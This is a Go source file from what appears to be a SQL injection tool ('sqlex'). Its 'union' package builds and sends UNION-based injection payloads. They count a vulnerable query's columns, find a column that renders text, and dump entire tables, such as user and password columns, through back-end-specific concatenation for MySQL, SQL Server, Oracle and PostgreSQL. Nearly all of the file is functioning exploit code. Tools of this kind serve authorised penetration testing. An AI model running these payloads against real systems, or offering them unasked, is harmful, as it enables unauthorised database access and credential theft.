// Package union prepares a UNION attack: how many columns the vulnerable
// SELECT returns, and which of them can carry a string back out.
//
// Those are the first two steps of the attack and they are separate questions.
// A UNION only parses if both sides project the same number of columns, so the
// injected side has to be padded to exactly that width. Padding it with NULLs
// proves the width but carries nothing: NULL fits any column type, which is
// the point of using it. To move data you need a column whose type accepts a
// string *and* which the application actually renders, and neither follows
// from the other.
//
// sqlex's extraction techniques are all inferential and never need either
// answer, but an operator moving to a UNION payload by hand needs both, and
// the column count is also a cheap, independent confirmation that the
// parameter really is concatenated into a SELECT rather than into something
// that merely errors on a quote.
package union

import (
	"context"
	"fmt"
	"html"
	"math/rand"
	"regexp"
	"strings"

	"github.com/SobhanYasami/sqlex/internal/config"
	"github.com/SobhanYasami/sqlex/internal/inject"
	"github.com/SobhanYasami/sqlex/internal/request"
	"github.com/SobhanYasami/sqlex/internal/utils"
)

// DefaultMaxColumns bounds both ramps. Real-world SELECTs in a filter clause
// are narrow; a target that accepts a padding this wide is answering "yes" to
// everything and the result would be meaningless anyway.
const DefaultMaxColumns = 30

// Probe records one padding width and how the target answered it.
type Probe struct {
	N        int
	Payload  string
	Status   int
	Length   int
	Accepted bool
	// Note explains a rejection ("HTTP 500", "MySQL error", "false page").
	Note string
}

// Result is the outcome of a column-count probe.
type Result struct {
	// Count is the agreed column count, or 0 when neither ramp concluded.
	Count int
	// UnionCount / OrderByCount are the two ramps' individual answers, kept
	// separately so a disagreement stays visible instead of being averaged
	// into a confident wrong number.
	UnionCount   int
	OrderByCount int
	// Payload is the full UNION payload that produced the extra NULL row.
	Payload string
	// NullList is the padding itself, e.g. "NULL,NULL,NULL".
	NullList string
	Probes   []Probe
	// OrderByRanOut records that the ORDER BY ramp accepted every ordinal it
	// tried without ever finding the boundary. That is not a measurement of
	// anything -- see the note in Detect -- so the count is withheld.
	OrderByRanOut bool
	// NoComment records that the confirmed vector carries no comment
	// terminator, which is the usual reason a UNION never parses: whatever
	// followed the injection point in the original statement is still there.
	NoComment bool
}

// Ctx carries everything a probe needs that is not per-request.
type Ctx struct {
	Inject inject.InjectCtx
	// Base is the unmodified response; TrueRef/FalseRef are the boolean
	// reference pages from detection, used to tell a surviving query from a
	// query the parser rejected on targets that swallow their errors.
	Base     *request.HTTPResponse
	TrueRef  *request.HTTPResponse
	FalseRef *request.HTTPResponse
	// Prefix and Suffix are the confirmed break-out and comment from the
	// injection vector, e.g. "' " and "-- wXyW".
	Prefix   string
	Suffix   string
	Backend  string
	TextOnly bool
	MaxCols  int
}

// fromClause is the dummy FROM that a bare SELECT needs on back ends which
// refuse a SELECT without one.
func fromClause(backend string) string {
	switch backend {
	case "Oracle":
		return " FROM DUAL"
	default:
		return ""
	}
}

// nullList returns "NULL,NULL,..." with n entries.
func nullList(n int) string {
	if n <= 0 {
		return ""
	}
	return strings.TrimSuffix(strings.Repeat("NULL,", n), ",")
}

// breakOut renders the prefix as a separator-safe lead-in.
//
// The payload is concatenated straight onto the parameter's original value, so
// whatever separates the two has to come from the prefix. A break-out like "' "
// carries its own space; an empty prefix (the vectors that inject a bare
// condition after a numeric value) carries nothing, and "1" + "UNION SELECT..."
// is the single token "1UNION". This mirrors what expandPayload does with an
// operator-supplied --prefix.
func breakOut(prefix string) string {
	if prefix == "" {
		return " "
	}
	if strings.HasSuffix(prefix, " ") {
		return prefix
	}
	return prefix + " "
}

// UnionPayload renders the padded UNION for a given width.
func UnionPayload(prefix, suffix, backend string, n int) string {
	return breakOut(prefix) + "UNION SELECT " + nullList(n) + fromClause(backend) + suffix
}

// orderByPayload renders the ORDER BY probe for a given ordinal.
func orderByPayload(prefix, suffix string, n int) string {
	return fmt.Sprintf("%sORDER BY %d%s", breakOut(prefix), n, suffix)
}

// acceptor returns the predicate that decides whether a probe's query ran.
//
// Three rejection modes, because targets differ in how loudly they fail: a
// status code the base request never returned, a DBMS error signature in the
// body, or -- for applications that swallow their errors and answer 200 with an
// empty result set -- a page that resembles the known-false reference more than
// the known-true one.
func acceptor(uctx Ctx) func(*request.HTTPResponse, string) (bool, string) {
	return func(resp *request.HTTPResponse, payload string) (bool, string) {
		if resp == nil {
			return false, "no response"
		}
		if utils.LooksBlocked(resp.StatusCode, resp.Text) {
			return false, "blocked"
		}
		if uctx.Base != nil && resp.StatusCode != uctx.Base.StatusCode {
			return false, fmt.Sprintf("HTTP %d", resp.StatusCode)
		}
		// Strip the reflected payload before looking for error text: the
		// payload itself contains "SELECT" and "NULL" and would otherwise
		// match a signature on a target that echoes it back.
		body := utils.StripPayloadEcho(resp.Text, payload)
		if dbms := utils.SearchPossibleDBMSErrors(body); dbms != "" {
			return false, dbms + " error"
		}
		// Some targets return 200 and an empty result set for a query that
		// did not parse. That page is the false page, and the boolean
		// references from detection are exactly what distinguishes it.
		if uctx.TrueRef != nil && uctx.FalseRef != nil {
			if hit, ok := utils.BooleanDecide(uctx.TrueRef, uctx.FalseRef, resp, uctx.TextOnly); ok && !hit {
				return false, "false page"
			}
		}
		return true, ""
	}
}

// Detect runs both ramps and reconciles them.
//
// The UNION ramp widens the padding until the query parses; the first width
// that parses is the column count. The ORDER BY ramp climbs ordinals until one
// is out of range; the last in-range ordinal is the column count. They fail in
// different ways — ORDER BY survives some filters that block UNION, UNION
// survives back ends that accept any ORDER BY ordinal — so running both and
// comparing is what makes the answer trustworthy.
//
// Either ramp reports a count only if it observed the boundary it was looking
// for. A ramp that ran to the ceiling without one measured nothing, and
// Result.Count is left at zero rather than filled with the ceiling.
func Detect(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	uctx Ctx,
) (*Result, error) {
	maxCols := uctx.MaxCols
	if maxCols <= 0 {
		maxCols = DefaultMaxColumns
	}
	res := &Result{}

	accepted := acceptor(uctx)

	fire := func(payload string) (*request.HTTPResponse, error) {
		return inject.Expression(ctx, cfg, rs, client, uctx.Inject, payload, false)
	}

	// -- UNION ramp: first width that parses --
	for n := 1; n <= maxCols; n++ {
		if err := ctx.Err(); err != nil {
			return res, err
		}
		payload := UnionPayload(uctx.Prefix, uctx.Suffix, uctx.Backend, n)
		resp, err := fire(payload)
		if err != nil {
			return res, fmt.Errorf("union probe n=%d: %w", n, err)
		}
		ok, note := accepted(resp, payload)
		res.Probes = append(res.Probes, Probe{
			N: n, Payload: payload, Status: resp.StatusCode,
			Length: len(resp.Text), Accepted: ok, Note: note,
		})
		if ok {
			res.UnionCount = n
			res.Payload = payload
			res.NullList = nullList(n)
			break
		}
	}

	// -- ORDER BY ramp: last ordinal in range --
	//
	// The boundary is the measurement: the ramp means something only if some
	// ordinal is eventually refused. Running to the ceiling with every ordinal
	// accepted means the target is not answering the question that was asked.
	// MySQL does this whenever the injection point is followed by more of the
	// original statement and there is no comment to cut it off: appending
	// "ORDER BY 16" to `WHERE id = 1 AND released=1` yields
	// `ORDER BY 16 AND released=1`, which MySQL parses as ordering by a boolean
	// *expression*. Every ordinal is legal, nothing is ever refused, and taking
	// the last one tried would report the probe ceiling as a column count.
	orderByFoundBoundary := false
	for n := 1; n <= maxCols; n++ {
		if err := ctx.Err(); err != nil {
			return res, err
		}
		payload := orderByPayload(uctx.Prefix, uctx.Suffix, n)
		resp, err := fire(payload)
		if err != nil {
			return res, fmt.Errorf("order by probe n=%d: %w", n, err)
		}
		ok, note := accepted(resp, payload)
		res.Probes = append(res.Probes, Probe{
			N: n, Payload: payload, Status: resp.StatusCode,
			Length: len(resp.Text), Accepted: ok, Note: note,
		})
		if !ok {
			orderByFoundBoundary = n > 1
			break
		}
		res.OrderByCount = n
	}
	if !orderByFoundBoundary {
		res.OrderByRanOut = res.OrderByCount >= maxCols
		res.OrderByCount = 0
	}

	res.NoComment = !hasCommentTerminator(uctx.Suffix)

	switch {
	case res.UnionCount > 0:
		// The UNION ramp is the direct evidence: it is the payload that
		// actually returns the extra row.
		res.Count = res.UnionCount
	case res.OrderByCount > 0:
		res.Count = res.OrderByCount
		res.NullList = nullList(res.Count)
		res.Payload = UnionPayload(uctx.Prefix, uctx.Suffix, uctx.Backend, res.Count)
	}
	return res, nil
}

// hasCommentTerminator reports whether the vector's suffix ends the statement.
// Without one, anything the application appended after the injection point is
// still part of the query, and a UNION spliced in ahead of it will not parse
// however wide it is padded.
func hasCommentTerminator(suffix string) bool {
	s := strings.TrimSpace(suffix)
	return strings.HasPrefix(s, "--") || strings.HasPrefix(s, "#") || strings.HasPrefix(s, "/*")
}

// Agree reports whether both ramps concluded and concluded the same number.
func (r *Result) Agree() bool {
	return r.UnionCount > 0 && r.OrderByCount > 0 && r.UnionCount == r.OrderByCount
}

// -- Finding a column that carries text ----------------------------------

// TextProbe records one column position tried with a string literal.
type TextProbe struct {
	// Position is 1-based, counting the projected columns left to right.
	Position int
	Payload  string
	Status   int
	Length   int
	// Parsed is true when the query ran: the column's type accepted a string.
	Parsed bool
	// Visible is true when the probe string came back in the response body.
	// Parsed without Visible means the column takes text but the application
	// never renders it, so it cannot carry data out of this endpoint.
	Visible bool
	Note    string
}

// TextResult is the outcome of a text-column search.
type TextResult struct {
	// Value is the string that was placed in each candidate column.
	Value string
	// Columns lists every 1-based position that both parsed and came back
	// visible, in order. These are the ones a UNION can carry data through.
	Columns []int
	// ParsedOnly lists positions that accepted the string but did not render.
	ParsedOnly []int
	// Payload is the full payload for the first usable column.
	Payload string
	Probes  []TextProbe
}

// quoteLiteral renders a string as a SQL literal for the given backend.
// Doubling an embedded quote is the portable escape; the probe value is
// normally alphanumeric, but a caller-supplied --union-value may not be.
func quoteLiteral(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

// TextPayload renders a UNION whose position-th column is a string literal and
// whose other columns are NULL.
func TextPayload(prefix, suffix, backend, value string, position, cols int) string {
	parts := make([]string, cols)
	for i := range parts {
		parts[i] = "NULL"
	}
	if position >= 1 && position <= cols {
		parts[position-1] = quoteLiteral(value)
	}
	return breakOut(prefix) + "UNION SELECT " + strings.Join(parts, ",") +
		fromClause(backend) + suffix
}

// randomProbeValue returns a token unlikely to occur in the page already.
// Letters only: a digit-leading token can be read as a number by a lenient
// back end, which would make a numeric column look string-compatible.
func randomProbeValue() string {
	const alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
	b := make([]byte, 6)
	for i := range b {
		b[i] = alphabet[rand.Intn(len(alphabet))]
	}
	return string(b)
}

// DetectTextColumn walks the projected columns, putting a string literal in
// one position at a time, and reports which positions carry text out.
//
// Two things have to be true for a column to be usable, and they are not the
// same thing. The query has to parse -- a numeric column rejects the literal
// and the statement errors -- and the value has to come back in the response,
// because a column the application selects but never prints cannot carry
// anything out of this endpoint. Both are recorded separately so a target
// where every column parses but only one renders is diagnosable rather than
// merely disappointing.
func DetectTextColumn(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	uctx Ctx,
	cols int,
	value string,
) (*TextResult, error) {
	if cols <= 0 {
		return nil, fmt.Errorf("column count is unknown; run the count probe first")
	}
	if value == "" {
		value = randomProbeValue()
	}
	res := &TextResult{Value: value}
	acc := acceptor(uctx)

	for pos := 1; pos <= cols; pos++ {
		if err := ctx.Err(); err != nil {
			return res, err
		}
		payload := TextPayload(uctx.Prefix, uctx.Suffix, uctx.Backend, value, pos, cols)
		resp, err := inject.Expression(ctx, cfg, rs, client, uctx.Inject, payload, false)
		if err != nil {
			return res, fmt.Errorf("text probe at column %d: %w", pos, err)
		}
		parsed, note := acc(resp, payload)
		// The echo of the payload itself contains the literal, so it has to go
		// before asking whether the *result row* carried the value back.
		body := utils.StripPayloadEcho(resp.Text, payload)
		visible := parsed && strings.Contains(body, value)
		if parsed && !visible {
			note = "accepted the string but did not render it"
		}
		res.Probes = append(res.Probes, TextProbe{
			Position: pos, Payload: payload, Status: resp.StatusCode,
			Length: len(resp.Text), Parsed: parsed, Visible: visible, Note: note,
		})
		switch {
		case visible:
			res.Columns = append(res.Columns, pos)
			if res.Payload == "" {
				res.Payload = payload
			}
		case parsed:
			res.ParsedOnly = append(res.ParsedOnly, pos)
		}
	}
	return res, nil
}

// -- Reading rows through the UNION --------------------------------------

// DumpResult is the outcome of a UNION-based row read.
type DumpResult struct {
	Columns []string
	Rows    [][]string
	Payload string
	// Truncated reports that the marker was found but at least one row could
	// not be split into the expected number of fields, which usually means a
	// value contained the separator or the page cut the row short.
	Truncated int
}

// concatExpr renders "col1 || sep || col2 || ..." for the backend, with every
// column cast to text and NULL-coalesced.
//
// Both parts matter. Without the cast, a non-text column is a type error on
// PostgreSQL and Oracle the moment it meets a string; without the coalesce, a
// single NULL field silently annihilates the whole concatenation on every back
// end except MySQL's CONCAT_WS -- so one empty password would drop that user's
// row entirely rather than showing an empty field.
func concatExpr(backend string, cols []string, sep string) string {
	lit := quoteLiteral(sep)
	parts := make([]string, 0, len(cols)*2-1)
	for i, c := range cols {
		if i > 0 {
			parts = append(parts, lit)
		}
		parts = append(parts, textCast(backend, c))
	}
	switch backend {
	case "MySQL":
		return "CONCAT(" + strings.Join(parts, ",") + ")"
	case "Microsoft SQL Server":
		return strings.Join(parts, "+")
	default: // PostgreSQL, Oracle, SQLite and anything else ANSI-ish
		return strings.Join(parts, "||")
	}
}

// textCast wraps one column so it is a non-NULL string.
func textCast(backend, col string) string {
	switch backend {
	case "MySQL":
		return "IFNULL(CAST(" + col + " AS CHAR),'')"
	case "Microsoft SQL Server":
		return "ISNULL(CAST(" + col + " AS NVARCHAR(4000)),'')"
	case "Oracle":
		return "NVL(CAST(" + col + " AS VARCHAR2(4000)),'')"
	default:
		return "COALESCE(CAST(" + col + " AS TEXT),'')"
	}
}

// DumpPayload renders the full UNION that reads table.cols through the given
// text column, fencing each row between markers.
func DumpPayload(prefix, suffix, backend, table string, cols []string, position, width int, marker, sep string) string {
	fenced := concatExpr(backend, cols, sep)
	lit := quoteLiteral(marker)
	switch backend {
	case "MySQL":
		fenced = "CONCAT(" + lit + "," + fenced + "," + lit + ")"
	case "Microsoft SQL Server":
		fenced = lit + "+" + fenced + "+" + lit
	default:
		fenced = lit + "||" + fenced + "||" + lit
	}
	parts := make([]string, width)
	for i := range parts {
		parts[i] = "NULL"
	}
	if position >= 1 && position <= width {
		parts[position-1] = fenced
	}
	return breakOut(prefix) + "UNION SELECT " + strings.Join(parts, ",") +
		" FROM " + table + suffix
}

// DumpTable reads every row of table.cols out in a single request.
//
// The values are fenced between a random marker rather than parsed out of the
// page structure. An application renders a UNION row through whatever template
// it uses for real rows -- tags, escaping and truncation included -- so keying
// on the marker is the only extraction that does not have to model the page.
func DumpTable(
	ctx context.Context,
	cfg *config.Config,
	rs *config.RunState,
	client *request.Client,
	uctx Ctx,
	table string,
	cols []string,
	position, width int,
) (*DumpResult, error) {
	if len(cols) == 0 {
		return nil, fmt.Errorf("no columns named; pass -C")
	}
	if position < 1 || position > width {
		return nil, fmt.Errorf("column %d is not a usable text column in a %d-column query", position, width)
	}
	marker := randomProbeValue()
	sep := randomProbeValue()
	payload := DumpPayload(uctx.Prefix, uctx.Suffix, uctx.Backend, table, cols, position, width, marker, sep)

	resp, err := inject.Expression(ctx, cfg, rs, client, uctx.Inject, payload, false)
	if err != nil {
		return nil, fmt.Errorf("union dump: %w", err)
	}
	if ok, note := acceptor(uctx)(resp, payload); !ok {
		return nil, fmt.Errorf("union dump rejected (%s); check the table and column names", note)
	}
	res := &DumpResult{Columns: cols, Payload: payload}

	// The payload echo carries the marker and the separator, so it has to go
	// before the body is scanned or the first "row" found is the request.
	body := utils.StripPayloadEcho(resp.Text, payload)
	re, err := regexp.Compile(regexp.QuoteMeta(marker) + `(.*?)` + regexp.QuoteMeta(marker))
	if err != nil {
		return nil, err
	}
	for _, m := range re.FindAllStringSubmatch(body, -1) {
		fields := strings.Split(html.UnescapeString(m[1]), sep)
		if len(fields) != len(cols) {
			res.Truncated++
			continue
		}
		res.Rows = append(res.Rows, fields)
	}
	if len(res.Rows) == 0 && res.Truncated == 0 {
		return res, fmt.Errorf("the query ran but no fenced row came back; column %d may not be rendered", position)
	}
	return res, nil
}
